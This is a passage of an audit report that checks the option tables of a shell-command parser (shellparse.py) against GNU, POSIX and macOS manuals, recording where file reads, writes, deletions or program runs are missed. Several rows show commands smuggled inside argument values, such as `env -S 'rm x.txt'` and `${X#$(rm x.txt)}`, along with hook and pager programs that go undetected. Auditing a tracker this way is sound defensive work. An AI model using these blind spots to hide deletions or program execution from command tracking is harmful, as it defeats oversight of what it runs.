3. W-doas-C: `doas -C /etc/doas.conf rm x.txt` -> deleted=x.txt; "No command is executed."
4. W-env-S: `env -S 'rm x.txt'` -> nothing (no skip noted); env splits the string and runs rm x.txt.
5. W-env-C: `env -C /tmp cat x.txt` -> reads=/w/x.txt; the file read is /tmp/x.txt.
6. W-xargs-I: `xargs -I NAME rm NAME` -> deleted=/w/NAME; NAME is replaced by each input line.
7. R-yarn-exec: `yarn exec 'rm x.txt'` -> progs=['rm x.txt']; the argument is a shell script, run from the workspace root.
8. R-pixi-run: `pixi run -e dev cat x.txt` -> progs=['dev']; `pixi run -n rm x.txt` -> deleted=x.txt (dry run only prints).
9. R-hatch-run: `hatch run test:rm x.txt` -> nothing; the text after the colon is the command, run in env `test`.
10. R-bunx: `bunx -p renovate renovate-config-validator` -> progs=['renovate']; the program run is renovate-config-validator.
11. I-node-check: `node -c app.js` -> executed=app.js; "Syntax check the script without executing."
12. I-ts-node: `ts-node --project tsconfig.json app.ts` -> executed=tsconfig.json, app.ts lost.
13. I-deno: `deno app.ts` -> skipped subcommand_not_script; "The run subcommand is optional".
14. I-sh: `sh -c -e 'rm x.txt'` -> progs=['-e'] (command_string is the first operand); `sh -o errexit run.sh` -> run.sh lost; `sh -n run.sh` -> executed (no-exec mode).
15. I-bash: `bash -O extglob run.sh` -> run.sh lost; `bash -D run.sh` -> executed (-D "implies the -n option").
16. I-lua: `lua -e "x=1" x.lua` -> x.lua not drawn; "After handling its options, lua runs the given script."
17. I-pwsh: `pwsh -file script.ps1` -> executed=['/w/ile', 'script.ps1'] ("All parameters are case-insensitive"); `pwsh -ep Bypass script.ps1` -> script lost.
18. IB-deno-skip: same as 13 (shellparse.py:1903-1905).
19. S-name: `1A=1 cat x.txt` -> reads=x.txt; `1A=1` is not a name (3.216), so it is the command name.
20. S-translate: `cat $"x.txt"` -> skipped dynamic; bash reads it as "x.txt".

CONTRADICTED parts inside PARTLY rows (worth fixing with the rows above):
- `ruby -c x.rb`, `php -l x.php`, `fish -n run.fish` -> executed; each manual says syntax check only.
- `command -p -v rm x.txt` -> deleted=x.txt; with -v nothing runs.
- `pnpm exec -c "rm x.txt"` / `pnpx -c "rm x.txt"` -> progs=['rm x.txt']; -c runs the command in a shell.
- `/usr/bin/time -o out.txt cat x.txt` (macOS page) -> progs=['out.txt'].
- `sudo -l -U alice cat x.txt` -> progs=['alice'].
- `npx -p pkg cmd` -> progs=['pkg'] (npx page: "-p" is shorthand for --package).
- Here-document backquotes: `cat <<EOF` / `` `rm y.txt` `` / `EOF` -> nothing drawn.
- `${X#$(rm x.txt)}` (pattern forms) -> substitution not read.
- `cat "a\$b.txt"` -> word text right but marked dynamic, so skipped.
- Long value options missing on many runners / interpreters (uv run --python, conda run --name, ionice --pid, bun --preload, deno run --config, julia -C, zsh -o, dash -o, fish -o): the value is taken as the program or script.

### rows-B-file-options

### Rows B: option tables for file and text programs (shellparse.py)

Code: kavach/lineage/shellparse.py in the `joined` worktree (read only). Line numbers are from that file.
Manuals opened: saved copies in the mapper-rules-sources folder where they exist (coreutils.texi, diffutils.texi,
tar.texi, ag.1.md, ack, perlrun.pod, fd.1, column.1.adoc, tree.1, xxd.1, shasum, bat.1.in, mawk.1,
gawk-invoking.html, posix-*.html, glibc-argument-syntax.html, posix-xbd-chap12.html, macos-*.man.txt).
Fetched for this check (official pages): GNU grep manual (gnu.org grep.html), GNU sed manual (gnu.org sed.html),
gawk manual "Options" node (gnu.org), jq.1.prebuilt (jqlang GitHub), ripgrep crates/core/flags/defs.rs (the
source the rg man page is generated from), mikefarah yq cmd/root.go, kislyuk yq README.rst, file.man (file
GitHub), binutils.texi (sourceware), man7.org find.1 / grep.1 / sed.1 / file.1 / strings.1, POSIX 2024 sort, head,
tail, find, dd, mkdir. macOS pages: local `man X | col -b` on this Mac (same way the code's [src: SED-MACOS],
[src: STAT-MACOS] were made). GNU findutils manual on gnu.org: not opened (returned a 404 page); man7 find.1 used.

Reader runs: `parse_shell(cmd, '/w')`, fields shown are the non-empty ones.

#### Part 1. VALUE_OPTS, one row per program

| row id | code (file:line) | what the row says | source cited | manual + section opened | manual sentence (short quote) | verdict | note |
|---|---|---|---|---|---|---|---|
| V-grep | shellparse.py:562-564 | grep options that take the next word: -e -f -m -A -B -C -d -D, --regexp --file --max-count --after/before-context --context --include --exclude --exclude-dir --exclude-from --label --group-separator | none cited | man7 grep.1 OPTIONS; GNU grep manual | "--binary-files=TYPE" ; "-D ACTION, --devices=ACTION" ; "-d ACTION, --directories=ACTION" | PARTLY | Every listed option does take a value. Missing long forms: `--binary-files`, `--devices`, `--directories` (glibc getopt lets a long option's value be the next word). `grep --binary-files text foo notes.txt` -> reader: searched `foo`, reads `notes.txt`. Real: `text` is the option's value, `foo` the pattern, `notes.txt` the file; the reader takes `text` as the pattern and draws `foo` as a searched path. Same with `--directories skip`. `--color[=WHEN]` correctly left out (optional value). |
| V-rg | shellparse.py:565-569 | rg value options (long list) | none cited | ripgrep defs.rs (flag definitions; `is_switch` false = takes a value) | "Search output of COMMAND for each PATH." (--pre) | PARTLY | All listed options take a value in defs.rs (-d alias `--maxdepth` too). Missing value options: `--engine`, `--type-clear`, `--dfa-size-limit`, `--regex-size-limit`, `--hostname-bin`, `--hyperlink-format`, `--field-context-separator`, `--generate`, `--max-bytes`, and in current master `-G/--glob-not`, `--in`, `--in0` (newer than some releases; release not checked). `rg --engine pcre2 foo src/main.rs` -> reader: searched `foo`, reads `src/main.rs`, pattern taken as `pcre2`. Also: `--pre COMMAND` and `--hostname-bin COMMAND` run a program, and `--in INPUTFILE` reads a file of paths; none is in FILE_READ_OPTS or drawn as executed: `rg --pre ./conv.sh foo src` -> reader: searched `src` only, `./conv.sh` not drawn. |
| V-ag | shellparse.py:570-571 | ag value options -G -m --file-search-regex --ignore --depth -g; -A/-B/-C left out (optional value) | [src: AG-MAN] | ag.1.md OPTIONS | "`-p --path-to-ignore STRING`: Provide a path to a specific .ignore file." | PARTLY | Listed ones match (-A/-B/-C "[LINES]" optional: correct to leave out). Missing: `--ignore-dir NAME`, `-p/--path-to-ignore STRING` (a file read), `--pager COMMAND` (a program), `--workers NUM`, `-W/--width NUM`, long `--max-count`. `ag -p ign.txt foo src` -> reader: searched `foo`, `src`; `ign.txt` taken as pattern, the real pattern `foo` drawn as a searched path, and the ignore file not drawn as read. |
| V-ack | shellparse.py:572-573 | ack value options -A -B --match -g; comment says -C, -m, --type are not written with a separate word | [src: ACK-MAN] | ack (POD) OPTIONS | "B<-t TYPE>, B<--type=TYPE>, B<--TYPE>" ; "B<-T TYPE>" ; "B<--type-add I<TYPE>:I<FILTER>:I<ARGS>>" | CONTRADICTED | The comment is right for -C [NUM], -m=NUM, --type=TYPE, but the same page writes `-t TYPE` and `-T TYPE` with a separate word, and `--type-add`, `--type-set`, `--type-del` with a space. Missing all five. Example `ack -t perl foo lib` -> reader: searched `foo`, `lib` (pattern taken as `perl`). Real: pattern `foo`, searches `lib`. |
| V-sed | shellparse.py:574 | sed value options -e -f --expression --file --line-length | none cited | GNU sed manual "Command-Line Options"; macOS man sed | GNU: "-e script", "-f script-file", "--line-length=N"; macOS: "-i extension Edit files in-place" | PARTLY | Listed ones are right for GNU and macOS. Not handled: `-i` / `-I` take a separate word (the backup extension) on macOS but `-i[SUFFIX]` is joined-only in GNU ("--in-place[=SUFFIX]"); this is the same kind of edition difference that DIALECT_OPTS was made for, but `-i`/`-I` are not there. `sed -i .bak 's/a/b/' notes.txt` -> reader: writes `notes.txt` AND `s/a/b/` (the script drawn as a written file). `sed -I .bak 's/a/b/' notes.txt` -> reads `notes.txt`, `s/a/b/` (no write at all; macOS -I edits in place). |
| V-awk | shellparse.py:575 | awk value options -f -v -F --file --assign --field-separator (also used by gawk, mawk via the alias loop) | none cited | POSIX awk SYNOPSIS; gawk manual "Options" | POSIX: "awk [-F sepstring] [-v assignment]... program"; gawk: "-E file / --exec file ... read awk program text from file", "-i source-file", "-e program-text" | PARTLY | Right for POSIX awk. gawk (same table through the alias loop, and often installed as `awk`) also has `-e/--source program-text`, `-E/--exec file`, `-i/--include source-file`, `-l/--load ext`, `-W gawk-opt`. `gawk -E prog.awk data.txt` -> reader: reads `data.txt` only; `prog.awk` (program file read and run) is taken as program text and not drawn. `gawk -i lib.awk '{print}' data.txt` -> `lib.awk` not drawn. mawk.1 SYNOPSIS not re-checked option by option. |
| V-jq | shellparse.py:576-577 | jq value options --indent, -L; -f/--from-file is a flag | [src: JQ-MAN] | jq.1.prebuilt INVOKING JQ | "-L directory / --library-path directory" ; "-f / --from-file: ... changes the filter argument to be interpreted as a filename" | PARTLY | --indent n, -L, and -f as a flag: supported. Missing the long form `--library-path`. `jq --library-path lib '.a' data.json` -> reader: reads `.a` and `data.json` (filter `.a` drawn as a read file; `lib` taken as the filter). |
| V-yq | shellparse.py:578 | yq value options -f --from-file -o --output-format -p --input-format -I --indent | none cited | mikefarah yq cmd/root.go; kislyuk yq README.rst | root.go: `"front-matter", "f"` "(extract\|process) first input as yaml front-matter"; `"from-file", ""` "Load expression from specified file."; kislyuk: "The -f option still means jq's --from-file." | CONTRADICTED | Two different programs are installed as `yq`. In mikefarah yq (the one with -o/-p/-I) `-f` is `--front-matter` and `--from-file` has no short form. In kislyuk yq `-f` is jq's --from-file, which in jq is a flag. Either way the row mixes the two. `yq -f extract '.a' doc.md` (mikefarah) -> reader: reads `.a` and `doc.md` (expression drawn as a file). Missing for mikefarah: `-s/--split-exp` (writes files), `--split-exp-file` (reads a file), `--expression`. |
| V-perl | shellparse.py:579-580 | perl value options -e -E; -I -M -m -F joined; -x -l -0 optional joined value | [src: PERLRUN] | perlrun.pod SYNOPSIS / Command Switches | "B<-e> I<commandline>" ; "B<-I>I<directory>" | SUPPORTED | -e/-E take a separate word; -I, -M, -m, -F are shown joined; -l, -0, -x, -i show optional joined values. The page does not say whether `-I dir` (separate word) also works; the reader treats the next word as an operand: `perl -I lib -ne 'print' data.txt` -> reads `data.txt` and `lib`. Not in manual either way; noted, not counted. |
| V-head | shellparse.py:581 | head value options -n -c --lines --bytes | none cited | coreutils.texi "head invocation"; macOS man head | "head [-n count \| -c bytes] [file ...]" (macOS); `-c [-]num`, `-n [-]num` (GNU) | SUPPORTED | Both editions. Obsolete `head -5` is read as flags (no value) and is harmless. |
| V-tail | shellparse.py:582 | tail value options -n -c --lines --bytes -s --pid --sleep-interval | none cited | coreutils.texi "tail invocation"; macOS man tail | GNU: "-s number", "--pid=pid"; macOS: "[-b number \| -c number \| -n number]" | SUPPORTED | GNU list right. macOS `-b number` and GNU `--max-unchanged-stats` are missing, but their values are numbers, which `is_pathish` already rejects. `-s` is not a macOS tail option (harmless). |
| V-sort | shellparse.py:583-584 | sort value options -k -t -o -T -S and long forms, --parallel | none cited | coreutils.texi "sort invocation" | "--compress-program prog ... Compress any temporary files with the program prog." (written `@w{ }@var{prog}`, a separate word) | PARTLY | Listed ones right (GNU; macOS synopsis also shows -k -S -T -t -o). Missing `--compress-program PROG` (a program sort runs), and `--random-source=FILE`, `--files0-from=FILE` (files read; the `=` form splits fine but nothing draws them). `sort --compress-program gzip data.txt` -> reader: reads `data.txt` and `gzip` (program drawn as a read file, not as run). |
| V-cut | shellparse.py:585 | cut value options -d -f -c -b and long forms | none cited | coreutils.texi "cut invocation"; macOS man cut | GNU: "-O string / --output-delimiter=string"; macOS: "cut -f list [-w \| -d delim]" | SUPPORTED | Listed ones right. GNU `-O/--output-delimiter` missing (`cut -f1 -O TAB data.csv` -> `TAB` read as a file; low impact). macOS `-w` is a flag and is correctly not listed. |
| V-uniq | shellparse.py:586 | uniq value options -f -s -w | none cited | coreutils.texi "uniq invocation"; POSIX uniq; macOS man uniq | "uniq [-cdiu] [-D[septype]] [-f num] [-s chars]" (macOS) | SUPPORTED | GNU -w also right. Long forms (`--skip-fields` etc.) missing but take numbers. |
| V-diff | shellparse.py:587-588 | diff value options -U -C -x -X -I -L --exclude --label -F; --unified/--context only joined | [src: GNU-DIFF] | diffutils.texi "diff Options" | "-D name", "-S file / --starting-file=file", "-W columns", "--from-file=file" | PARTLY | Listed ones right, and the comment about --unified[=LINES]/--context[=LINES] is right. Missing `-D NAME`, `-S FILE`, `-W COLUMNS`. `diff -D DEBUG a.c b.c` -> reader: reads `DEBUG`, `a.c`, `b.c` (macro name drawn as a read file). `-X FILE` / `--exclude-from` reads a file but diff has no FILE_READ_OPTS entry: `diff -r -X ex.txt d1 d2` -> `ex.txt` not drawn. `--from-file=F` / `--to-file=F` name compared files; not drawn. |
| V-tar | shellparse.py:589-592 | tar value options -f -C -X -T -b -I -H and long --file --directory --exclude --exclude-from --use-compress-program --format --transform --strip-components | [src: GNU-TAR] | tar.texi "Long Options", "All Options", "Short Option Summary" | "-F command", "-V name", "-g snapshot-file", "-K name", "-L num", "-N date"; long value "can be separated ... by any amount of white space" | PARTLY | Listed ones right. Missing short value options -F (info script: a program), -V (label), -g (snapshot file, read and written), -K, -L, -N; missing long `--files-from` (!), `--to-command`, `--newer`, `--label`, `--listed-incremental`, `--index-file`, `--info-script`, `--owner`, `--group`, `--mode`, `--mtime` and others. `tar -c -f a.tar -V MyLabel src` -> reader: reads `MyLabel`, `src`. `tar -x -f a.tar --files-from list.txt` -> reader: reads `a.tar` only (`list.txt` lost). `-I prog`, `--use-compress-program`, `--to-command=CMD`, `-F CMD` run programs; none is drawn as executed: `tar -x -f a.tar --to-command=./hook.sh` -> reads `a.tar` only. |
| V-sdiff | shellparse.py:593 | sdiff value options -o --output | [src: GNU-SDIFF] | diffutils.texi "sdiff Options" | "-o file / --output=file Put merged output into file." ; "-I regexp", "-w columns", "--diff-program=program" | PARTLY | -o right. Missing `-I REGEXP`, `-w COLUMNS`; `--diff-program=PROGRAM` (a program run, `=` form) not drawn. `sdiff -I foo -o m.txt a.txt b.txt` -> `foo` drawn as a read file (from the rule, not run). |
| V-find | shellparse.py:594 | find: empty set (find has its own handler, lines 2056-2081) | none cited | man7 find.1 SYNOPSIS / OPTIONS; POSIX find | "find [-H] [-L] [-P] [-D debugopts] [-Olevel] [starting-point...]" ; "-files0-from file ... Read the starting points from file" | SUPPORTED | Empty set is right because find's primaries are single-dash words handled by the handler, not by `_split_args`. Handler gaps (outside this table): `-D debugopts` and `-Olevel` before the start points are not skipped, so `find -D tree src -name x` and `find -O2 src -name x` draw nothing searched; `-files0-from file` is not drawn as read. Also `find . -name x` draws nothing searched because `is_pathish('.')` is false (`.` matches `_NUMERIC`). |
| V-tee | shellparse.py:604 | tee: no value options | none cited | posix-tee.html; coreutils.texi "tee invocation" | POSIX "tee [-ai] [file...]"; GNU "--output-error[=mode]" (optional, joined) | SUPPORTED | |
| V-cp | shellparse.py:605 | cp value options -t -S --target-directory --suffix | none cited | coreutils.texi "Target directory", "Backup options"; macOS man cp | GNU: "-S suffix", "-t directory"; macOS: "cp [-f \| -i \| -n] [-aclNPpSsvXx] source_file target_file" | CONTRADICTED | Right for GNU. On macOS `-S` is a flag inside `[-aclNPpSsvXx]` and there is no `-t`. Which edition runs is not in the command, the same case DIALECT_OPTS handles for stat. `cp -S a.txt b.txt` -> reader: nothing (macOS: copies `a.txt` to `b.txt`). |
| V-mv | shellparse.py:606 | mv value options -t -S --target-directory --suffix | none cited | coreutils.texi; macOS man mv | macOS: "mv [-f \| -i \| -n] [-hv] source target" | SUPPORTED | GNU right; macOS has neither -t nor -S (so they cannot be misread there). |
| V-install | shellparse.py:607 | install value options -t -m -o -g -S and long --target-directory --mode --owner --group | none cited | coreutils.texi "install invocation"; macOS man install | GNU: "--strip-program=program"; macOS: "install [-bCcpSsUv] [-B suffix] [-D destdir] [-f flags] [-g group] [-h hash] [-l linkflags] [-M metalog] ... [-T tags]" | CONTRADICTED | macOS `-S` is a flag; macOS value options -B, -D, -f, -h, -l, -M (metalog file written), -T are missing (GNU -D and -T are flags, so these are edition-dependent). GNU long `--suffix` missing; `--strip-program=PROG` runs a program, not drawn. `install -S a.txt /opt/b.txt` -> reader: nothing. |
| V-ln | shellparse.py:608 | ln value options -t -S --target-directory --suffix | none cited | coreutils.texi; macOS man ln | macOS: "ln [-L \| -P \| -s [-F]] [-f \| -iw] [-hnv] source_file [target_file]" | SUPPORTED | GNU right; macOS has no -t/-S. |
| V-rm | shellparse.py:609 | rm: no value options | none cited | coreutils.texi "rm invocation" | "--interactive[=when]" (optional, joined) | SUPPORTED | |
| V-touch | shellparse.py:610 | touch value options -d -t -r --date --reference | none cited | coreutils.texi "touch invocation"; macOS man touch | GNU "-r file / --reference=file"; macOS "[-A [-][[hh]mm]SS] ... [-r file]" | SUPPORTED | macOS `-A` missing; its value is numeric (harmless). `-r FILE` is a file looked at; it is not drawn (no FILE_READ entry); minor. |
| V-ls | shellparse.py:640-642 | ls value options -I --ignore -w --width --sort --format --time-style -T --hide --block-size | [src: GNU-LS] | coreutils.texi ls nodes; macOS man ls | macOS: "-I Prevent -A from being automatically set", "-T ... display complete time information", "-w Force raw printing"; "-D format" | CONTRADICTED | Right for GNU. On macOS `-I`, `-T`, `-w` are flags and `-D format` takes a value (GNU `-D` is a flag). Not in DIALECT_OPTS. `ls -lT notes` -> reader: nothing searched (macOS lists `notes`). GNU long `--time`, `--quoting-style`, `--indicator-style`, `--tabsize` also missing (`ls --time atime docs` -> `atime` drawn as searched). |
| V-tree | shellparse.py:643 | tree value options -L -I -P --filelimit -o --charset | none cited | tree.1 SYNOPSIS / OPTIONS | "[-H [-]baseHREF] [-T title] ... [--gitfile[=]file] ... [--infofile[=]file]" | PARTLY | Listed ones right. Missing `-T title`, `-H baseHREF`, `--gitfile`, `--infofile`, `--hintro`, `--houtro` (files read), `--timefmt`, `--sort`, `--compress`, `--scheme`, `--authority`. `tree -T MyTitle src` -> reader: searched `MyTitle`, `src`. |
| V-du | shellparse.py:644 | du value options -d --max-depth --exclude -B --block-size -t --threshold -X | none cited | coreutils.texi "du invocation"; macOS man du | GNU "-X file / --exclude-from=file", "--files0-from=file"; macOS "[-I mask]" | PARTLY | Listed ones right (GNU; macOS has -d -B -t). Missing long `--exclude-from`, macOS `-I mask`. `-X FILE` reads a file but du has no FILE_READ entry: `du -X ex.txt src` -> `ex.txt` not drawn. |
| V-fd | shellparse.py:645-649 | fd value options (list), -g a flag, -x/-X start a command | [src: FD-MAN] | fd.1 OPTIONS | "--change-newer-than, --newer or --changed-after can be used as aliases." ; "--change-older-than or --older" | PARTLY | Listed ones right; -g flag right. Missing the documented aliases `--newer`, `--changed-after`, `--change-newer-than`, `--older`, `--change-older-than`. `fd --newer 2d foo src` -> reader: searched `foo`, `src` (pattern taken as `2d`). `--ignore-file path` reads a file: no FILE_READ entry, `fd --ignore-file ign.txt foo src` -> `ign.txt` not drawn. |
| V-base64 | shellparse.py:650 | base64 value options -w --wrap | none cited | coreutils.texi "base64 invocation"; macOS man base64 | macOS: "base64 [-h \| -D \| -d] [-b count] [-i input_file] [-o output_file]" | CONTRADICTED | Right for GNU (GNU `-i` is --ignore-garbage, a flag). macOS: `-b count`, `-i input_file`, `-o output_file` take values; `-o` names a file written. `base64 -i in.bin -o out.txt` -> reader: reads `in.bin` and `out.txt` (the output file drawn as a read, no write). |
| V-column | shellparse.py:651-652 | column value options -s -c -o -N -R -H -W -l; -t a flag | [src: COLUMN-UTIL-LINUX] [src: COLUMN-MACOS] | column.1.adoc OPTIONS; macos-column.man.txt | "*-n, --table-name* _name_" ; "*-O, --table-order* _columns_" ; "*-S, --use-spaces* _number_" | PARTLY | Listed ones right; -t flag right in both. util-linux also gives values to -S, -C, -T, -E, -O, -n, -r, -i, -p, --wrap-separator, --table-colorscheme and every long form (`--separator`, `--output-separator`, `--table-columns`, ...). `column -t -n mytable data.txt` -> reader: reads `mytable`, `data.txt`. |
| V-fold | shellparse.py:653 | fold value options -w --width | none cited | coreutils.texi; macOS man fold | "fold [-bs] [-w width] [file ...]" | SUPPORTED | |
| V-nl | shellparse.py:654 | nl value options -b -d -f -h -i -n -s -v -w | none cited | coreutils.texi "nl invocation"; macOS man nl | "-l number / --join-blank-lines=number" | PARTLY | Listed ones right. `-l NUM` missing (numeric value, harmless). |
| V-od | shellparse.py:655 | od value options -A -j -N -t -w -S | none cited | coreutils.texi "od invocation"; macOS man od | GNU "-w n", "-S bytes"; macOS "[-A base] [-j skip] [-N length] [-t type]" | SUPPORTED | Long forms missing (values are radix letters / numbers / type letters; low impact). |
| V-xxd | shellparse.py:656 | xxd value options -c -g -l -o -s -n | none cited | xxd.1 OPTIONS | "-l len \| -len len" ; "-n name \| -name name" ; "-R when" | PARTLY | Listed letters right. Missing `-R when`. xxd also spells options as single-dash words (`-len`, `-cols`, `-groupsize`, `-name`, `-seek`); `_split_args` reads `-len` as `-l` + value `en`. With xxd's handler (second operand = output file) this turns the input into a written file: `xxd -R always in.bin` -> reader: reads `always`, writes `in.bin`; `xxd -len 16 in.bin` -> writes `in.bin`; `xxd -seek 10 in.bin out.hex` -> writes `in.bin`, `out.hex` lost. |
| V-strings | shellparse.py:657 | strings value options -n -t -e --bytes | none cited | binutils.texi "strings"; man7 strings.1 SYNOPSIS; macOS man strings | "[-U method] [--unicode=method] ... [-T bfdname] [--target=bfdname] ... [-s] [--output-separator sep_string]" | PARTLY | Listed ones right (macOS has -n, -t). Missing `-U`, `-T`, `-s` (texi: "supply any string to be used as the output record separator"), long `--radix`, `--encoding`, `--target`, `--unicode`, `--output-separator`. `strings -T elf64-x86-64 a.out` -> `elf64-x86-64` drawn as a read file. |
| V-stat | shellparse.py:658-659 | stat value options -c --format --printf; -f/-t in DIALECT_OPTS | [src: GNU-STAT] | coreutils.texi "stat invocation"; macos-stat.man.txt | GNU "-c / --format=format"; macOS "[-f format \| -l \| -r \| -s \| -x] [-t timefmt]" | SUPPORTED | |
| V-iconv | shellparse.py:660 | iconv value options -f -t -o --from-code --to-code --output | none cited | posix-iconv.html; man7 iconv.1; macOS man iconv | POSIX "iconv [-cs] -f frommap -t tomap [file...]"; glibc "-o outputfile Use outputfile for output." | SUPPORTED | Note: POSIX says a `-f`/`-t` value with a slash "shall be interpreted as the pathname of a charmap file" (a file read); not drawn. |
| V-join | shellparse.py:661 | join value options -1 -2 -t -e -o -a -v -j | none cited | coreutils.texi "join invocation"; posix-join.html | "-a file-number", "-1 field", "-o field-list" | SUPPORTED | |
| V-paste | shellparse.py:662 | paste value options -d --delimiters | none cited | coreutils.texi; posix-paste.html | "paste [-s] [-d list] file ..." | SUPPORTED | |
| V-cmp | shellparse.py:663 | cmp value options -i -n --ignore-initial --bytes | none cited | diffutils.texi "cmp Options" | "-i skip / --ignore-initial=skip", "-n count / --bytes=count" | SUPPORTED | |
| V-file | shellparse.py:664 | file value options -m -f -F --magic-file --files-from --separator | none cited | man7 file.1; file.man; macOS man file | "[-e testname] [-F separator] [-f namefile] [-m magicfiles] [-P name=value]" | PARTLY | Listed ones right. Missing `-e testname` / `--exclude`, `-P name=value` / `--parameter`. `file -P bytes=1 x.bin` -> reader: reads `bytes=1`, `x.bin`. `-f namefile` and `-m magicfiles` read files but file has no FILE_READ entry: `file -f names.txt` -> nothing drawn. |
| V-shasum | shellparse.py:665 | shasum value options -a --algorithm | none cited | shasum (Perl script usage text) | "-a, --algorithm   1 (default), 224, 256, 384, 512, 512224, 512256" | SUPPORTED | |
| V-mkdir | shellparse.py:666 | mkdir value option -m | [src: POSIX-MKDIR] | POSIX mkdir SYNOPSIS; coreutils.texi | "mkdir [-p] [-m mode] dir..." | SUPPORTED | GNU `--mode=mode` uses `=` (handled). |

#### Part 2. DIALECT_OPTS, alias loop, TWO_VALUE_OPTS, PATTERN_OPTS, FILE_READ_OPTS, FILE_WRITE_OPTS

| row id | code (file:line) | what the row says | source cited | manual + section opened | manual sentence (short quote) | verdict | note |
|---|---|---|---|---|---|---|---|
| D-stat | shellparse.py:684-688 | stat -f, -t: flags in GNU, take a value on macOS, so the next word is not read | [src: GNU-STAT] [src: STAT-MACOS] | coreutils.texi "stat invocation"; macos-stat.man.txt | GNU "-f / --file-system", "-t / --terse" (no value); macOS "[-f format ...] [-t timefmt]" | SUPPORTED | |
| D-sed | shellparse.py:686-688 | sed -l: `-l N` in GNU, a flag on macOS | [src: GNU-SED] [src: SED-MACOS] | GNU sed manual; macOS man sed | GNU "-l N / --line-length=N"; macOS "-l Make output line buffered." | SUPPORTED | Missing from DIALECT_OPTS by the same test: sed `-i` / `-I` (macOS "-i extension" separate word; GNU "--in-place[=SUFFIX]" joined only). See V-sed for the wrong write. |
| D-gsed | shellparse.py:688 | gsed -l treated as edition-dependent | none cited for gsed | GNU sed manual (does not name `gsed`) | not in manual | NOT IN MANUAL | No page opened says what `gsed` is. If `gsed` is GNU sed under another name, `-l N` always takes a value and the dialect entry is not needed (it only skips one word, so it is safe). |
| D-missing | shellparse.py:688 | (absent) other options whose value depends on the edition | none | macOS man ls / cp / install / base64 vs coreutils.texi | see V-ls, V-cp, V-install, V-base64 | CONTRADICTED | By the rule the code states at lines 684-687, these also belong in DIALECT_OPTS: ls -I -T -w -D, cp -S, install -S -D -T (and macOS -B -f -h -l -M), base64 -i (and macOS -b -o), sed -i -I. Today GNU's reading is applied to all of them. |
| A-egrep / A-fgrep | shellparse.py:689 | egrep, fgrep take grep's value options | none cited | GNU grep manual "What happened to egrep and fgrep?"; macos-zgrep.man.txt NAME | "commands egrep and fgrep that were the counterparts of the modern 'grep -E' and 'grep -F'" | SUPPORTED | |
| A-zgrep | shellparse.py:689 | zgrep takes grep's value options | none cited in this line ([src: MACOS-ZGREP] at line 478) | macos-zgrep.man.txt | "zgrep, zegrep, and zfgrep act like grep, egrep, and fgrep" | SUPPORTED | GNU gzip's zgrep script not opened. |
| A-gsed | shellparse.py:689 | gsed takes sed's value options | none cited | GNU sed manual | not in manual (name `gsed`) | NOT IN MANUAL | Same as D-gsed. |
| A-gawk | shellparse.py:689 | gawk takes awk's value options | none cited here ([src: GAWK-INVOKING] at line 478) | gawk manual "Options" | "-E file / --exec file", "-i source-file / --include source-file", "-e program-text / --source program-text", "-l ext / --load ext" | PARTLY | gawk has these extra value options; awk's set lacks them (see V-awk). `gawk -E prog.awk data.txt` -> `prog.awk` not drawn. |
| A-mawk | shellparse.py:690 | mawk takes awk's value options | none cited here ([src: MAWK-MAN] at line 478) | mawk.1 OPTIONS | "-W exec file  Program text is read from file and this is the last option." | PARTLY | -F, -f, -v right; `-W` takes a value in mawk and is missing. `mawk -W exec prog.awk data.txt` -> `exec` taken as program, `prog.awk` and `data.txt` drawn as data files read. |
| A-gojq | shellparse.py:690 | gojq takes jq's value options | none cited | gojq README.md (differences section) | "gojq does not support some flags; `--ascii-output, -a` ..., `--seq` ..." | PARTLY | The README lists flags gojq lacks; it does not list --indent or -L either way. Not contradicted; not fully stated. |
| A-fdfind | shellparse.py:690 | fdfind takes fd's value options | none cited | fd README.md | "the binary is called `fdfind` as the binary name `fd` is already used by another package" | SUPPORTED | Also the fd handler at line 1749 covers `fdfind`. |
| A-batcat | shellparse.py:690 | batcat takes cat's value options | none cited here ([src: BAT-README] at line 488) | bat.1.in OPTIONS; bat-README.md | "-l, --language <language>" ; "--theme <theme>" ; "--pager <command>" ; README: "the executable is named `batcat` instead of `bat`" | CONTRADICTED | `batcat` is bat, not cat. `cat` has no VALUE_OPTS entry, so `batcat` gets an empty set; `bat` itself also has no entry. bat value options include -l, -H, -m, -r, --file-name, --diff-context, --tabs, --wrap, --terminal-width, --color, --italic-text, --decorations, --paging, --pager (a program), --theme, --style, --ignored-suffix, --nonprintable-notation, --binary. `batcat -l python notes` -> reader: reads `notes`, `python`; `bat --pager less notes.md` -> reads `less`, `notes.md`. |
| T-jq | shellparse.py:697 | jq two-value options --arg --argjson --slurpfile --rawfile | none cited | jq.1.prebuilt | "--arg name value", "--argjson name JSON-text", "--slurpfile variable-name filename", "--rawfile variable-name filename" | SUPPORTED | Only the second word is kept as the option value (the file name for --slurpfile/--rawfile), which is what FILE_READ needs. |
| T-gojq | shellparse.py:697-698 | gojq same four | none cited | gojq README.md | not stated in the README | NOT IN MANUAL | README does not list these options; nothing contradicts. |
| T-yq | shellparse.py:698 | yq --arg takes two values | none cited | mikefarah yq cmd/root.go; kislyuk yq README.rst | root.go defines no `arg` flag; kislyuk: "yq takes YAML input, converts it to JSON, and pipes it to jq" | PARTLY | True only for kislyuk yq (jq's options); mikefarah yq has no `--arg`. Which yq is installed is not in the command. |
| P-grep | shellparse.py:700 | grep -e -f --regexp --file supply the pattern | none cited | man7 grep.1 | "-e PATTERNS, --regexp=PATTERNS" ; "-f FILE, --file=FILE Obtain patterns from FILE" | SUPPORTED | |
| P-rg | shellparse.py:700 | rg -e -f --regexp --file supply the pattern | none cited | ripgrep defs.rs | -e "PATTERN", -f "PATTERNFILE" | SUPPORTED | |
| P-ag | shellparse.py:701 | ag: no pattern options | none cited | ag.1.md | "`ag` [_options_] _pattern_ [_path ..._]" | SUPPORTED | -g is handled apart (line 1964). |
| P-ack | shellparse.py:701 | ack --match supplies the pattern | none cited | ack POD | "B<--match I<PATTERN>> Specify the I<PATTERN> explicitly." | SUPPORTED | -f / -g handled apart (line 1959). |
| P-sed | shellparse.py:701 | sed -e -f --expression --file supply the script | none cited | GNU sed manual; macOS man sed | "-e script", "-f script-file" | SUPPORTED | |
| P-awk | shellparse.py:702 | awk -f --file supply the program | none cited | POSIX awk; gawk "Options"; mawk.1 | POSIX "awk [-F sepstring] -f progfile"; gawk "-E file", "-e program-text"; mawk "-W exec file" | PARTLY | Right for POSIX awk. gawk -E/--exec, -e/--source and mawk -W exec also supply the program and are missing. Empty program: see S5. |
